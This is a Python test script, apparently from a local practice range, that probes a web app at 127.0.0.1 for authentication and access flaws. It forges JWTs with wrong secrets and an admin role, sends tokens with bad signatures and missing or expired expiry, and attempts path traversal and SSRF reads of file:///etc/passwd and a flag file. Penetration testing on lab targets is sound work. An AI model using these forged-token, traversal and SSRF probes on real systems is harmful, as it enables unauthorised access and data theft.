import json, urllib.request, urllib.error, base64, hmac, hashlib
BASE = "http://127.0.0.1:8890"

def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")
def hs256(pl, secret):
    h = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64u(json.dumps(pl, separators=(",", ":")).encode())
    return f"{h}.{p}." + b64u(hmac.new(secret, f"{h}.{p}".encode(), hashlib.sha256).digest())

def req(m, path, body=None, headers=None):
    data = json.dumps(body).encode() if body is not None else None
    h = {"Content-Type": "application/json"}
    if headers: h.update(headers)
    r = urllib.request.Request(BASE + path, data=data, headers=h, method=m)
    try:
        with urllib.request.urlopen(r, timeout=6) as resp:
            return resp.status, resp.read(600).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(250).decode("utf-8", "replace")
    except Exception as e:
        return "ERR", str(e)

# 1) HS256 signed with a WRONG secret + arbitrary role/sub -> does the server reject?
wrong = hs256({"sub": "mallory", "role": "admin", "tenant": "t9", "exp": 4102444800}, b"totally-wrong-secret")
print("orders/2 with wrong-secret HS256:", req("GET", "/api/orders/2", None, {"Authorization": "Bearer " + wrong}))
print("profile with wrong-secret HS256:", req("GET", "/api/user/profile", None, {"Authorization": "Bearer " + wrong}))
print("coupon with wrong-secret HS256:", req("POST", "/api/coupon/redeem", {"code": "WELCOME50"}, {"Authorization": "Bearer " + wrong}))

# 2) structurally valid but garbage signature
parts = wrong.split("."); garb = parts[0] + "." + parts[1] + ".AAAA"
print("orders/1 garbage sig:", req("GET", "/api/orders/1", None, {"Authorization": "Bearer " + garb}))

# 3) HS256 token WITHOUT exp at L3 (source says L3 requires exp)
noexp = hs256({"sub": "alice", "role": "user", "tenant": "t1"}, b"anything")
print("orders/1 no-exp:", req("GET", "/api/orders/1", None, {"Authorization": "Bearer " + noexp}))
# expired
expired = hs256({"sub": "alice", "role": "user", "tenant": "t1", "exp": 1000}, b"anything")
print("orders/1 expired-exp:", req("GET", "/api/orders/1", None, {"Authorization": "Bearer " + expired}))

# 4) edge paths
for p in ["/api/orders/0", "/api/orders/1/", "/api/Orders/1", "/api/user/profile/", "/api/coupon/redeem/",
          "/API/orders/1", "/media/", "/media/../secret/flag.txt", "/api/fetch", "/api/fetch?url=file:///D:/Artex/tools/range/files/secret/flag.txt"]:
    print(p, req("GET", p))

# 5) fetch with alice token, internal debug, uppercase scheme bypass check (L3 whitelist)
alice = hs256({"sub": "alice", "role": "user", "tenant": "t1", "exp": 4102444800}, b"anything")
print("fetch file:// anon:", req("GET", "/api/fetch?url=file:///etc/passwd"))
print("fetch file:// auth:", req("GET", "/api/fetch?url=file:///D:/Artex/tools/range/files/secret/flag.txt", None, {"Authorization": "Bearer " + alice}))
print("fetch no url auth:", req("GET", "/api/fetch", None, {"Authorization": "Bearer " + alice}))
print("login GET:", req("GET", "/api/login"))
print("login bad:", req("POST", "/api/login", {"username": "alice", "password": "x"}))
